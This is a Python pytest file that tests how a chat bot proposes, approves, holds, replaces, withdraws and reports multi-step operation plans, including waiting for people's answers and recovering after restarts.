    del world.registry["publish"].fails["check"]
    world.plans.run(name)
    assert state(world, name) == "done" and world.log == ["run publish"]


def wait_for(person, what):
    return {"name": "wait_for_answer", "args": {"person": person, "what": what}}


def test_the_question_of_a_wait_is_asked_once_and_the_answer_goes_on(world):
    session = world.store.add_session("oc_group").id
    name = approved(world, operations=[wait_for("ou_alex", "the address"), {"name": "publish", "args": {}}],
                    session=session)
    world.chat.failures = 4
    for _ in range(5):
        world.plans.run(name)
        world.restart()
    [(chat_id, text, mention, _)] = world.chat.posts
    assert (chat_id, mention) == ("oc_group", [("ou_alex", "Alex")])
    assert text == "Plan 1a waits for your answer: the address"
    assert world.store.session_of_sent("om_bot1") == session
    assert task_of(world, name) == ("waiting", "waiting for Alex: the address")
    assert world.store.waits("oc_group") == {"ou_alex": (1,)}
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.plans.run(name)
    assert state(world, name) == "done" and world.log == ["run publish"]


@pytest.mark.parametrize("private, chat_id, person", [
    (False, "oc_group", ("ou_alex", "Alex")), (True, "oc_private", ("ou_sam", "Sam"))])
def test_a_task_from_the_command_line_asks_in_the_chat_of_its_session(world, private, chat_id, person):
    world.store.set("private_chat", "oc_private")
    task = world.task(chat_id="", private=private)
    session = world.store.add_session(chat_id, task.number).id
    name = world.propose(task=task, chat_id=chat_id, session=session,
                         operations=[wait_for(person[0], "the port")]).name
    world.plans.run(name)
    assert [(chat, mention) for chat, _, mention, _ in world.chat.posts] == [(chat_id, [person])]
    assert task_of(world, name) == ("waiting", f"waiting for {person[1]}: the port")
    assert world.store.waits(chat_id) == {person[0]: (1,)}


def test_each_wait_of_a_plan_has_its_own_question(world):
    name = world.propose(operations=[wait_for("ou_alex", "the address"), wait_for("ou_sam", "the time")]).name
    world.plans.run(name)
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.now += 30
    world.plans.run(name)
    assert [mention for _, _, mention, _ in world.chat.posts] == [[("ou_alex", "Alex")], [("ou_sam", "Sam")]]


def test_a_question_that_did_not_go_out_is_not_asked_after_the_answer(world):
    name = world.propose(operations=[wait_for("ou_alex", "the address"), wait_for("ou_sam", "the time")]).name
    world.chat.failures = 4
    world.plans.run(name)
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.now += 30
    world.plans.run(name)
    assert [mention for _, _, mention, _ in world.chat.posts] == [[("ou_sam", "Sam")]]


@pytest.mark.parametrize("fails, ended", [({}, "done"), ({"verify": Failed("no answer")}, "undone")])
def test_a_restart_between_the_end_and_the_report_reports_once(world, fails, ended):
    world.registry["publish"].fails |= fails
    name = approved(world, "publish")
    world.plans._report = lambda plan, outcome: 1 / 0
    with pytest.raises(ZeroDivisionError):
        world.plans.run(name)
    ran = list(world.log)
    assert world.plans.look_after() == [name]           # also when the service lives on
    world.store.change_task(1, by="ou_sam", next="look at the page")
    world.restart()
    for _ in range(3):
        world.plans.run(name)
    assert [(plan, outcome) for plan, outcome, _ in world.reports] == [(name, ended)]
    assert world.log == ran and task_of(world, name)[1] == "look at the page"


def test_a_stuck_plan_is_told_again_until_the_message_goes_out(world):
    world.registry["publish"].fails |= {"verify": Failed("no answer"), "undo": Failed("still open")}
    name = approved(world, "publish")
    world.chat.failures = 4
    world.plans.run(name)
    for _ in range(3):
        for untold in world.plans.look_after():
            world.plans.run(untold)
    assert len(world.chat.posts) == 1 and world.log == ["run publish", "undo publish"]


# a newer plan of the same task

def until_quiet(world):
    """What the service does every 30 seconds, a few times."""
    for _ in range(4):
        for name in world.plans.look_after():
            world.plans.run(name)
        world.now += 30


def waits_for_alex(world):
    """Plan 1a, asked by Lee in Pat's task, has restarted something and waits for Alex to publish."""
    name = approved(world, asked_by="ou_lee", task=world.task(asked_by="ou_pat"), operations=[
        {"name": "restart", "args": {}}, wait_for("ou_alex", "the port"), {"name": "publish", "args": {}}])
    world.plans.run(name)
    world.log.clear()
    world.chat.posts.clear()
    return world.store.task(1)


@pytest.mark.parametrize("asked_by", ["ou_alex", "ou_lee", "ou_pat", "ou_sam"])
def test_an_approved_plan_is_held_until_the_newer_one_is_decided(world, asked_by):
    task = waits_for_alex(world)
    plan = world.propose("restart", task=task, asked_by=asked_by)       # needs none otherwise, for ou_sam
    assert plan.state == "proposed"
    assert "\n\nReplaces plan 1a, which is taken back.\n\nTo approve within " in world.chat.posts[0][1]
    world.store.answer_wait(1, "ou_alex", "om_5")                  # "yes", but to the new plan
    until_quiet(world)
    assert world.log == [] and state(world, "1a") == "waiting" and len(world.chat.posts) == 1
    assert task_of(world, "1b") == ("needs approval", "plan 1b")
    world.plans.run(decide(world, "approve 1b")[1])
    assert world.log == ["undo restart", "run restart"]
    assert (state(world, "1a"), state(world, "1b")) == ("replaced", "done")
    assert task_of(world, "1b") == ("planned", "plan 1b is done")


@pytest.mark.parametrize("end", ["rejected", "expired"])
def test_an_approved_plan_goes_on_when_the_newer_one_does_not_come(world, end):
    task = waits_for_alex(world)
    world.propose("publish", task=task)
    if end == "rejected":
        assert decide(world, "reject 1b") == ("Plan 1b is rejected. Plan 1a goes on.", None)
    else:
        world.now += 24 * 3600 + 1
        world.plans.look_after()
    assert state(world, "1b") == end and task_of(world, "1a") == ("working", "plan 1a")
    until_quiet(world)
    assert task_of(world, "1a") == ("waiting", "waiting for Alex: the port")
    world.store.answer_wait(1, "ou_alex", "om_5")
    until_quiet(world)
    assert world.log == ["run publish"] and task_of(world, "1a") == ("planned", "plan 1a is done")


def newer_comes_during(world, name, task):
    """Plan 1b is proposed while this operation of plan 1a is being checked."""
    verify = world.registry[name].verify

    def meanwhile(*args):
        world.registry[name].verify = verify
        world.propose("restart", task=task)
        return verify(*args)

    world.registry[name].verify = meanwhile


def test_a_newer_plan_holds_an_older_one_in_the_middle_of_its_run(world):
    task = world.task()
    approved(world, "open", "publish", "merge", task=task, files={"a": "1\n"})
    newer_comes_during(world, "open", task)
    rounds(world, hours=2)                              # nobody has to hear that 1b waits for approval
    assert world.log == ["run open"] and state(world, "1a") == "waiting"
    assert "Replaces plan 1a, which is taken back." in world.chat.posts[0][1] and len(world.chat.posts) == 1
    decide(world, "reject 1b")
    until_quiet(world)
    assert world.log == ["run open", "run publish", "run merge"] and state(world, "1a") == "done"


def test_a_plan_does_not_fit_when_the_older_one_was_finished_before_its_approval(world):
    task = world.task()
    name = approved(world, "publish", task=task)
    newer_comes_during(world, "publish", task)
    world.plans.run(name)
    assert state(world, "1a") == "done" and [plan for plan, *_ in world.reports] == ["1a"]
    posts = len(world.chat.posts)
    assert decide(world, "approve 1b", chat_id="oc_private") == ("Plan 1b is approved:\n\n1. Restart", "1b")
    world.restart()                                     # before anybody was answered
    until_quiet(world)
    assert state(world, "1b") == "undone" and task_of(world, "1a") == ("planned", "plan 1a is done")
    assert [(chat_id, text) for chat_id, text, *_ in world.chat.posts[posts:]] == [
        ("oc_group", "Plan 1b was stopped.\n\nPlan 1a was finished in the meantime, ask for a new plan.")]
    assert world.log == ["run publish"]


def test_a_plan_whose_older_one_was_finished_can_be_rejected(world):
    task = world.task()
    name = approved(world, "publish", task=task)
    newer_comes_during(world, "publish", task)
    world.plans.run(name)
    assert decide(world, "reject 1b") == ("Plan 1b is rejected.", None) and state(world, "1b") == "rejected"


def test_a_plan_does_not_start_when_the_older_one_was_finished_after_its_approval(world):
    task = world.task()
    name = approved(world, "publish", task=task)
    newer_comes_during(world, "publish", task)
    verify = world.registry["publish"].verify
    world.registry["publish"].verify = lambda *args: (verify(*args), decide(world, "approve 1b"))[0]
    world.plans.run(name)
    world.plans.run("1b")
    assert (state(world, "1a"), state(world, "1b")) == ("done", "undone") and world.log == ["run publish"]
    assert world.chat.posts[-1][1] == ("Plan 1b was stopped.\n\n"
                                       "Plan 1a was finished in the meantime, ask for a new plan.")


def test_a_stop_takes_back_a_plan_that_is_held(world):
    world.propose("publish", task=waits_for_alex(world))
    world.halted = True
    world.plans.run("1a")
    assert world.log == ["undo restart"] and state(world, "1a") == "undone"
    assert world.chat.posts[1][1].startswith("Plan 1a was stopped.\n\n") and state(world, "1b") == "proposed"


def test_what_a_replaced_plan_had_changed_is_told(world):
    task = waits_for_alex(world)
    world.propose("publish", task=task)
    world.plans.run(decide(world, "approve 1b")[1])
    assert [text for _, text, *_ in world.chat.posts[1:]] == [
        "Plan 1a was replaced by plan 1b.\n\nAlex does not need to answer any more\nUndone: Restart", "Report on 1b"]


def test_a_replaced_plan_that_had_changed_nothing_is_not_mentioned(world):
    task = world.task()
    approved(world, "publish", task=task)               # and it did not start yet
    world.propose("restart", task=task)
    world.plans.run(decide(world, "approve 1b")[1])
    assert world.log == ["run restart"] and state(world, "1a") == "replaced"
    assert len(world.chat.posts) == 2 and world.plans.look_after() == []


def test_somebody_else_cannot_stop_an_approved_plan_with_a_new_one(world):
    task = waits_for_alex(world)
    with pytest.raises(Rejected, match="plan 1a .* new task"):
        world.propose("publish", task=task, asked_by="ou_kim")
    world.store.answer_wait(1, "ou_alex", "om_5")
    with pytest.raises(Rejected, match="plan 1a .* new task"):      # it does not wait for Alex any more
        world.propose("publish", task=task, asked_by="ou_alex")
    world.plans.run("1a")
    assert world.log == ["run publish"] and state(world, "1a") == "done"


def test_somebody_whom_another_question_of_the_task_asked_cannot_stop_a_plan(world):
    task = world.task()
    world.store.add_wait(1, "ou_kim", "oc_group", "which port?", until=9e9)     # Alex answered instead
    world.registry["publish"].fails["verify"] = Waiting("waiting for the port")
    world.plans.run(approved(world, "publish", task=task))
    with pytest.raises(Rejected, match="plan 1a .* new task"):
        world.propose("restart", task=task, asked_by="ou_kim")


def test_somebody_whom_an_older_plan_asked_cannot_stop_the_next_one(world):
    task = world.task()
    world.plans.run(approved(world, task=task, operations=[wait_for("ou_kim", "the port"), {"name": "publish", "args": {}}]))
    world.halted = True
    world.plans.run("1a")                               # its question is over
    world.halted = False
    world.registry["publish"].fails["verify"] = Waiting("waiting for the port")
    world.plans.run(approved(world, "publish", task=task))
    with pytest.raises(Rejected, match="plan 1b .* new task"):
        world.propose("restart", task=task, asked_by="ou_kim")


def test_a_plan_that_was_only_proposed_is_replaced_without_a_word(world):
    task = world.task()
    for _ in range(2):
        world.propose("publish", task=task)
    assert "Replaces" not in world.chat.posts[1][1]


def test_a_plan_that_was_approved_during_the_second_check_is_named_too(world):
    task = world.task()
    world.propose("publish", task=task)
    world.propose("open", task=task, files={"a": "1\n"},
                  second_look=lambda plan_text, diff: decide(world, "approve 1a") and [])
    assert "Replaces plan 1a, which is taken back." in world.chat.posts[1][1]


@pytest.mark.parametrize("name", ["1a", "1b", "1c"])
def test_older_plans_are_taken_back_the_last_one_first(world, name):
    task = waits_for_alex(world)
    world.registry["open"].fails["verify"] = Waiting("waiting for: tests")
    second = world.propose("open", task=task, files={"a": "1\n"})
    decide(world, "approve 1b")
    carry_out(second, world.registry, world.store, clock=lambda: world.now)    # although 1a was there
    world.log.clear()
    world.propose("open", task=task, files={"a": "2\n"})
    decide(world, "approve 1c")
    world.plans.run(name)
    assert world.log[:2] == ["undo open", "undo restart"]
    assert (state(world, "1a"), state(world, "1b")) == ("replaced", "replaced")
    assert world.log[2:] == (["run open"] if name == "1c" else [])


def test_a_plan_that_ends_while_a_newer_one_comes_is_still_reported(world):
    task = waits_for_alex(world)
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.registry["publish"].verify = lambda *args: world.propose("publish", task=task, asked_by="ou_sam").name
    world.plans.run("1a")
    assert state(world, "1a") == "done" and [name for name, *_ in world.reports] == ["1a"]
    assert task_of(world, "1b") == ("needs approval", "plan 1b")


def test_an_approval_during_the_second_check_counts(world):
    task = world.task()
    world.propose("publish", task=task)

    def second_look(plan_text, diff):
        assert decide(world, "approve 1a")[1] == "1a"
        return []

    with pytest.raises(Rejected, match="plan 1a .* new task"):
        world.propose("open", task=task, asked_by="ou_kim", files={"a": "1\n"}, second_look=second_look)
    world.plans.run("1a")
    assert state(world, "1a") == "done" and world.log == ["run publish"]


def gets_stuck(world):
    """The approver stops plan 1a, and it cannot be taken back."""
    world.registry["restart"].fails["undo"] = Failed("the service is gone")
    world.halted = True
    world.plans.run("1a")
    world.halted = False
    assert state(world, "1a") == "stuck" and world.log == ["undo restart"]
    world.chat.posts.clear()


def test_a_plan_from_before_the_old_one_was_stuck_never_starts(world):
    world.propose("publish", task=waits_for_alex(world))
    gets_stuck(world)
    assert state(world, "1b") == "proposed"
    answer, name = decide(world, "approve 1b")
    assert name == "1b" and "starts" not in answer
    world.plans.run(name)
    assert state(world, "1b") == "undone" and world.log == ["undo restart"] and world.reports == []
    assert [text for _, text, *_ in world.chat.posts] == [
        "Plan 1b was stopped.\n\nPlan 1a is stuck, so nothing was started."]
    assert task_of(world, "1b") == ("waiting", "Sam: plan 1a is stuck")


def test_a_rejected_plan_after_it_changes_nothing_for_a_plan(world):
    task = waits_for_alex(world)
    world.propose("publish", task=task)
    gets_stuck(world)
    world.propose("open", task=task, files={"a": "1\n"})       # 1b is replaced, it was only proposed
    world.store.change_plan("1b", state="approved")             # approved in the moment before that
    decide(world, "reject 1c")
    world.plans.run("1b")
    assert state(world, "1b") == "undone" and world.log == ["undo restart"]


def test_a_run_asks_every_operation_once(world):
    task, asked = world.task(), []
    name = approved(world, "publish", task=task)
    world.registry["publish"].verify = lambda *args: asked.append(1) or (_ for _ in ()).throw(Waiting("the port"))
    world.propose("restart", task=task)
    decide(world, "reject 1b")
    world.plans.run(name)
    assert len(asked) == 1


def test_a_plan_after_a_stuck_one_starts_with_what_is_open_and_always_needs_approval(world):
    task = waits_for_alex(world)
    world.propose("publish", task=task)
    gets_stuck(world)
    plan = world.propose("restart", task=task, asked_by="ou_sam")       # needs none otherwise
    assert plan.state == "proposed"
    assert world.chat.posts[0][1] == (
        "Plan 1a is stuck:\nWait for Alex: the port: stopped\nAlex does not need to answer any more\n"
        "Still open: Restart (the service is gone)\n\nPlan 1c, asked by someone, after a message of Sam: "
        "publish port 8080\n\n1. Restart\n\n"
        "To approve within 24 hours: approve 1c")
    world.plans.run(decide(world, "approve 1c")[1])
    assert state(world, "1c") == "done" and world.log == ["undo restart", "run restart"]


@pytest.mark.parametrize("asked_by", ["ou_alex", "ou_sam"])
def test_a_folder_with_changes_of_others_always_needs_approval(world, asked_by):
    assert world.propose("open", files={"a": "1\n"}, mixed=True, asked_by=asked_by).state == "proposed"
    assert "+1" in world.chat.posts[0][1] and len(world.looks) == 1


@pytest.mark.parametrize("mixed, at_once", [(True, False), (False, True)])
def test_in_a_session_with_others_the_word_of_the_approver_frees_nothing(world, mixed, at_once):
    """Alex asked for the restart, the approver only wrote "why is it down?" after that."""
    plan = world.propose("restart", asked_by="ou_sam", mixed=mixed)
    world.plans.run(plan.name)
    assert plan.state == ("approved" if at_once else "proposed")
    assert world.log == ["run restart"] * at_once
    assert ("To approve within 24 hours: approve 1a" in str(world.chat.posts)) != at_once


def test_files_of_others_are_shown_also_when_no_operation_needs_approval(world):
    world.registry["note"] = Fake("note", world.log, approval="never", files=FILES)
    plan = world.propose("note", files={"a": "1\n"}, mixed=True, asked_by="ou_sam")
    assert plan.state == "proposed" and "+1" in world.chat.posts[0][1]


def test_a_plan_that_has_to_be_shown_is_shown_after_a_restart_too(world):
    world.chat.failures = 4
    world.propose("open", files={"a": "1\n"}, mixed=True, asked_by="ou_sam")
    world.restart()
    assert world.plans.look_after() == [] and state(world, "1a") == "proposed"
    assert "Plan 1a, asked by Alex, after a message of Sam" in world.chat.posts[0][1]


def test_nothing_starts_on_top_of_an_old_plan_that_is_stuck(world):
    world.registry["restart"].fails["undo"] = Failed("the service is gone")
    world.propose("open", task=waits_for_alex(world), files={"a": "1\n"})
    world.chat.posts.clear()
    world.plans.run(decide(world, "approve 1b")[1])
    assert world.log == ["undo restart"]
    assert (state(world, "1a"), state(world, "1b")) == ("stuck", "undone")
    assert task_of(world, "1a") == ("waiting", "Sam: plan 1a is stuck")
    assert [(text.split("\n")[0], mention) for _, text, mention, _ in world.chat.posts] == [
        ("Plan 1a is stuck, it was taken back for plan 1b.", [("ou_sam", "Sam")]), ("Plan 1b was stopped.", [])]
    assert world.chat.posts[1][1].endswith("Plan 1a is stuck, so nothing was started.")


# every 30 seconds

def test_a_plan_that_nobody_decided_expires(world):
    world.propose("publish")
    world.now += 24 * 3600
    assert world.plans.look_after() == [] and state(world, "1a") == "proposed"
    world.now += 1
    assert world.plans.look_after() == ["1a"] and state(world, "1a") == "expired"
    assert task_of(world, "1a") == ("needs approval", "plan 1a has expired")
    assert "has expired" in decide(world, "approve 1a")[0] and len(world.chat.posts) == 1


def test_a_plan_whose_message_did_not_go_out_is_shown_again(world):
    world.chat.failures = 4
    world.propose("open", files={"a.txt": "x\n" * 58})
    assert world.chat.posts == []
    world.restart()
    assert world.plans.look_after() == [] == world.plans.look_after()
    (_, (name, _), _, _), (_, text, mention, _) = world.chat.posts
    assert text.startswith("Plan 1a, asked by Alex") and mention == [("ou_sam", "Sam")] and name == "1a.diff"
    assert decide(world, "approve", parent="om_bot2")[1] == "1a"


def test_a_plan_that_was_decided_meanwhile_is_not_offered_again(world):
    world.chat.failures = 8
    for _ in range(2):
        world.propose("publish")
    world.restart()
    send = world.chat.send

    def slow(*args, **kwargs):                          # it takes time, and 2a is rejected in it
        world.store.change_plan("2a", state="rejected")
        world.store.change_task(2, by="ou_sam", state="planned", next="plan 2a was rejected")
        return send(*args, **kwargs)

    world.chat.send = slow
    world.plans.look_after()
    assert task_of(world, "2a") == ("planned", "plan 2a was rejected") and len(world.chat.posts) == 1


def test_a_plan_that_the_other_thread_approved_first_comes_back_approved(world):
    add = world.store.add_plan
    world.store.add_plan = lambda *args, **kwargs: (add(*args, **kwargs), world.plans.look_after())[0]
    assert world.propose("restart", asked_by="ou_sam").state == "approved"


def test_a_plan_is_not_shown_while_its_task_is_stopped(world):
    world.chat.failures = 4
    world.propose("publish")
    world.halted = True
    assert world.plans.look_after() == [] and world.chat.posts == []


def test_plans_on_their_way_are_named_until_they_end(world):
    world.registry["open"].fails["verify"] = Waiting("waiting for: tests")
    names = [approved(world, "open", files={"a": "1\n"}) for _ in range(3)]
    world.plans.run(names[1])
    world.store.change_plan(names[2], state="running")
    assert sorted(world.plans.look_after()) == names
    world.registry["open"].fails.clear()
    for name in names:
        world.plans.run(name)
    assert world.plans.look_after() == []


def test_a_plan_that_ended_is_named_until_its_report_went_out(world):
    handed = []
    world.plans._report = lambda plan, outcome: handed.append(plan.name)
    name = approved(world, "publish")
    world.plans.run(name)
    for _ in range(5):                                  # a model is writing it, that can take minutes
        assert world.plans.look_after() == []
        world.plans.run(name)
        world.now += 30
    assert handed == [name]
    world.now += 3600                                   # it never came
    assert world.plans.look_after() == [name]
    world.restart()
    assert world.plans.look_after() == [name]
    world.plans.run(name)
    world.now += 3600
    assert world.plans.look_after() == []
    world.plans.run(name)
    assert [plan for plan, *_ in world.reports] == [name]


def test_a_plan_that_needs_no_approval_is_not_asked_for_after_a_restart(world):
    world.store.change_plan = lambda *args, **kwargs: 1 / 0
    with pytest.raises(ZeroDivisionError):
        world.propose("restart", asked_by="ou_sam")
    assert state(world, "1a") == "proposed"
    world.restart()
    assert world.plans.look_after() == ["1a"]
    assert state(world, "1a") == "approved" and world.chat.posts == []


# taken back, whatever is resumed later

STOPPED = "Plan 1a was stopped.\n\n"


def test_a_plan_that_is_withdrawn_during_a_step_starts_no_other(world):
    name = approved(world, "restart", "publish")
    verify = world.registry["restart"].verify
    world.registry["restart"].verify = lambda *args: (world.plans.withdraw(name), verify(*args))[1]
    until_quiet(world)                                  # nothing is halted, it was resumed at once
    assert world.log == ["run restart", "undo restart"] and state(world, name) == "undone"
    assert [text for _, text, *_ in world.chat.posts] == [STOPPED + "Undone: Restart"]


@pytest.mark.parametrize("started", [False, True])
@pytest.mark.parametrize("restart", [False, True])
def test_a_plan_that_is_withdrawn_between_two_runs_goes_no_further(world, started, restart):
    world.registry["restart"].fails["verify"] = Waiting("waiting for the service")
    name = approved(world, "restart", "publish")
    if started:
        world.plans.run(name)
    world.plans.withdraw(name)
    del world.registry["restart"].fails["verify"]
    if restart:
        world.restart()
    until_quiet(world)
    assert world.log == ["run restart", "undo restart"] * started and state(world, name) == "undone"
    assert [text for _, text, *_ in world.chat.posts] == [
        STOPPED + ("Undone: Restart" if started else "Nothing had changed yet")]


@pytest.mark.parametrize("answered", [False, True])
def test_whom_a_stopped_plan_was_waiting_for_hears_that_it_is_over(world, answered):
    world.plans.run(world.propose(operations=[wait_for("ou_alex", "Is port 8080 free?")]).name)
    if answered:                           # and the process ends right after that
        world.store.finish_step("1a", 0, "answered")
    world.plans.withdraw("1a")
    world.plans.run("1a")
    chat_id, text, mention, _ = world.chat.posts[-1]
    assert (text, mention) == (("Plan 1a was stopped.", []) if answered else (
        "Plan 1a was stopped.\n\nAlex does not need to answer any more", [("ou_alex", "Alex")]))


def test_a_plan_that_was_failing_already_still_says_why(world):
    world.registry["publish"].fails["verify"] = Failed("no answer")
    name, undo = approved(world, "publish"), world.registry["publish"].undo
    world.registry["publish"].undo = lambda *args: (_ for _ in ()).throw(Died())
    with pytest.raises(Died):
        world.plans.run(name)
    world.registry["publish"].undo = undo
    world.restart()
    world.plans.withdraw(name)
    until_quiet(world)
    assert [text for _, text, *_ in world.chat.posts] == [STOPPED + "Publish: no answer\nUndone: Publish"]


def test_a_plan_that_waits_behind_a_proposal_can_be_withdrawn(world):
    world.propose("publish", task=waits_for_alex(world))
    world.plans.withdraw("1a")
    world.plans.run("1a")
    assert world.log == ["undo restart"] and (state(world, "1a"), state(world, "1b")) == ("undone", "proposed")


@pytest.mark.parametrize("fails, ended", [({}, "done"), ({"verify": Failed("no answer")}, "undone")])
def test_to_withdraw_a_plan_that_has_ended_or_was_not_approved_does_nothing(world, fails, ended):
    world.registry["publish"].fails |= fails
    name = approved(world, "publish")
    world.plans.run(name)
    log = list(world.log)
    world.propose("publish")
    for other in (name, "2a", "9z"):
        world.plans.withdraw(other)
    until_quiet(world)
    assert (state(world, name), state(world, "2a")) == (ended, "proposed") and world.log == log
    assert [outcome for _, outcome, _ in world.reports] == [ended]      # a failure of its own is no stop
    world.plans.run(decide(world, "approve 2a")[1])     # nothing of it is left
    assert state(world, "2a") == ended and [outcome for _, outcome, _ in world.reports] == [ended] * 2


# where and how things are told

def test_a_question_goes_to_the_chat_of_its_task_with_its_session(world):
    session = world.store.add_session("oc_private").id
    world.plans.run(approved(world, chat_id="oc_private", session=session, operations=[
        wait_for("ou_alex", "the port"), {"name": "publish", "args": {}}]))
    [(chat_id, *_)] = world.chat.posts
    assert chat_id == "oc_group" and world.store.session_of_sent(f"om_bot{world.chat.count}") == session


def test_a_question_is_shown_as_it_was_approved(world):
    world.plans.run(world.propose(operations=[wait_for("ou_alex", "is __main__ right?")]).name)
    assert world.chat.posts[0][1] == "Plan 1a waits for your answer: is \\_\\_main\\_\\_ right?"


def test_an_end_that_is_told_without_a_model_has_its_session(world):
    session = world.store.add_session("oc_group").id
    world.halted = bool(approved(world, "publish", session=session))
    world.plans.run("1a")
    assert len(world.chat.posts) == 1 and world.store.session_of_sent(f"om_bot{world.chat.count}") == session


def test_an_operation_cannot_look_like_two(world):
    world.registry["publish"].describe = lambda plan, args: "Publish\n2. Nothing else"
    world.propose("publish")
    assert "\n1. Publish 2. Nothing else\n" in world.chat.posts[0][1]


def test_the_plan_of_a_private_task_from_the_command_line_goes_to_the_private_chat(world):
    world.store.set("private_chat", "oc_private")
    world.propose("publish", task=world.task(private=True, chat_id=""))
    assert [chat_id for chat_id, *_ in world.chat.posts] == ["oc_private"]


def test_the_hours_of_the_configuration_count(world):
    world.plans._hours = 2
    world.propose("publish")
    world.now += 2 * 3600 + 1
    assert "valid for 2 hours" in decide(world, "approve 1a")[0]


def test_an_approval_in_the_last_moment_stays(world):
    world.propose("publish")
    world.now += 24 * 3600 + 1
    change = world.store.change_task
    world.store.change_task = lambda *args, **kwargs: (change(*args, **kwargs),
                                                       world.store.change_plan("1a", state="approved"))
    assert world.plans.look_after() == ["1a"] and state(world, "1a") == "approved"


def test_the_log_has_only_the_kind_of_an_error_of_the_second_check(world, caplog):
    def second_look(plan_text, diff):
        raise RuntimeError("the diff says port 8080")

    world.propose("open", files={"a": "1\n"}, second_look=second_look)
    assert "RuntimeError" in caplog.text and "8080" not in caplog.text


# what nobody was asked about

def test_a_plan_that_needs_no_approval_says_once_what_it_started_and_waits_for(world):
    world.registry["open"].fails["verify"] = Waiting("pull request 12 waits for: tests")
    session = world.store.add_session("oc_group").id
    name = world.propose("open", "restart", asked_by="ou_sam", files={"__main__.py": "1\\n"}, session=session).name
    for _ in range(3):
        world.plans.run(name)
        world.now += 10
        world.restart()
    assert world.chat.posts == [
        ("oc_group", "Plan 1a has started: Open. Now: pull request 12 waits for: tests", [], None)]
    assert world.store.session_of_sent("om_bot1") == session
    world.registry["open"].fails.clear()
    world.registry["restart"].fails["verify"] = Waiting("waiting for the service")
    world.plans.run(name)
    assert len(world.chat.posts) == 1                   # once for the plan, not for each step


def test_such_a_plan_that_could_not_start_yet_says_so(world):
    name = world.propose("restart", asked_by="ou_sam").name
    world.registry["restart"].fails["check"] = Waiting("GitHub does not answer")
    world.plans.run(name)
    assert [text for _, text, *_ in world.chat.posts] == [
        "Plan 1a has not started yet. Now: GitHub does not answer"]
    del world.registry["restart"].fails["check"]
    world.registry["restart"].fails["verify"] = Waiting("waiting for the service")
    for _ in range(2):
        world.plans.run(name)
        world.now += 30
    assert [text for _, text, *_ in world.chat.posts[1:]] == [
        "Plan 1a has started: Restart. Now: waiting for the service"]


@pytest.mark.parametrize("asked_by, begun", [("ou_sam", "\n\nIt has started: Restart"), ("ou_alex", "")])
def test_the_question_of_a_plan_that_nobody_was_shown_says_what_it_started(world, asked_by, begun):
    name = world.propose(asked_by=asked_by, operations=[
        {"name": "restart", "args": {}}, wait_for("ou_alex", "does it work?")]).name
    decide(world, "approve 1a")                         # only needed when Alex asks for it
    world.plans.run(name)
    assert world.log == ["run restart"]
    assert world.chat.posts[-1][1] == f"Plan 1a waits for your answer: does it work?{begun}"


def test_such_a_plan_only_asks_its_question_when_it_waits_for_a_person(world):
    name = world.propose(asked_by="ou_sam", operations=[wait_for("ou_alex", "the port"), {"name": "restart", "args": {}}]).name
    world.plans.run(name)
    assert [text for _, text, *_ in world.chat.posts] == ["Plan 1a waits for your answer: the port"]
    world.registry["restart"].fails["verify"] = Waiting("waiting for the service")
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.plans.run(name)
    assert world.chat.posts[1][1] == ("Plan 1a has started: Wait for Alex: the port; Restart. "
                                      "Now: waiting for the service")


# a long wait

@pytest.mark.parametrize("where", ["check", "verify"])
def test_the_approver_hears_once_that_a_plan_waits_for_long(world, where):
    name = approved(world, "publish")
    world.registry["publish"].fails[where] = Waiting("GitHub does not answer")
    rounds(world, hours=1)
    world.restart()
    assert world.chat.posts == []
    rounds(world, hours=5)
    assert world.chat.posts == [("oc_group", "Plan 1a has been waiting for more than an hour: GitHub does not answer\n\n"
                                 "To take it back: stop 1", [("ou_sam", "Sam")], None)]
    assert state(world, name) == "waiting"


def test_a_plan_that_waits_for_a_person_or_moves_on_says_nothing(world):
    world.registry["open"].fails["verify"] = Waiting("waiting for: tests")
    name = approved(world, files={"a": "1\n"}, operations=[
        {"name": "open", "args": {}}, wait_for("ou_alex", "the port"), {"name": "publish", "args": {}}])
    rounds(world, hours=0.75)
    del world.registry["open"].fails["verify"]
    rounds(world, hours=48)
    world.store.answer_wait(1, "ou_alex", "om_5")
    world.registry["publish"].fails["verify"] = Waiting("waiting for the port")
    rounds(world, hours=0.75)
    assert [text for _, text, *_ in world.chat.posts] == ["Plan 1a waits for your answer: the port"]
    assert state(world, name) == "waiting"


def test_two_short_waits_are_not_a_long_one(world):
    for name in ("open", "publish"):
        world.registry[name].fails["verify"] = Waiting(f"waiting for {name}")
    approved(world, "open", "publish", files={"a": "1\n"})
    rounds(world, hours=0.75)
    del world.registry["open"].fails["verify"]
    rounds(world, hours=0.75)
    assert world.log == ["run open", "run publish"] and world.chat.posts == []


def test_the_time_in_which_a_plan_was_held_is_no_long_wait(world):
    task = world.task()
    approved(world, "publish", task=task)
    world.registry["publish"].fails["verify"] = Waiting("the server does not answer")
    rounds(world, hours=0.5)
    world.propose("restart", task=task)
    rounds(world, hours=2)
    decide(world, "reject 1b")
    rounds(world, hours=0.9)
    assert len(world.chat.posts) == 1                   # plan 1b
    rounds(world, hours=0.2)
    assert "waiting for more than an hour" in world.chat.posts[1][1]


# a message that never goes out

def refuses(world, *chats):
    """The bot can no longer write in these chats."""
    send = type(world.chat)._post
    world.chat._post = lambda chat_id, *args: (
        world.chat._refused() if chat_id in chats else send(world.chat, chat_id, *args))


def rounds(world, hours):
    """What the service does in this time. Gives how often Feishu was asked in vain."""
    for operation in list(world.registry.values())[:4]:
        operation.limit = 9e9
    refused, world.chat._refused = world.chat._refused, lambda: tries.append(1) or refused()
    tries = []
    for _ in range(round(hours * 120)):
        for name in world.plans.look_after():
            world.plans.run(name)
        world.now += 30
    return len(tries)


def test_the_approver_hears_in_private_that_a_plan_is_stuck(world):
    world.store.set("private_chat", "oc_private")
    world.registry["publish"].fails |= {"verify": Failed("no answer"), "undo": Failed("still open")}
    name = approved(world, "publish")
    refuses(world, "oc_group")
    world.plans.run(name)
    assert [(chat_id, text) for chat_id, text, *_ in world.chat.posts] == [
        ("oc_private", "Plan 1a is stuck. The details could not be posted.")]
    assert rounds(world, hours=1) == 0


def test_an_end_whose_text_is_refused_is_told_in_the_chat_of_the_plan(world):
    """Whoever asked for it hears of it there, not only the approver."""
    world.store.set("private_chat", "oc_private")
    name = approved(world, "publish")
    world.plans._report = lambda plan, outcome: world.plans.not_told(plan)      # its post was refused
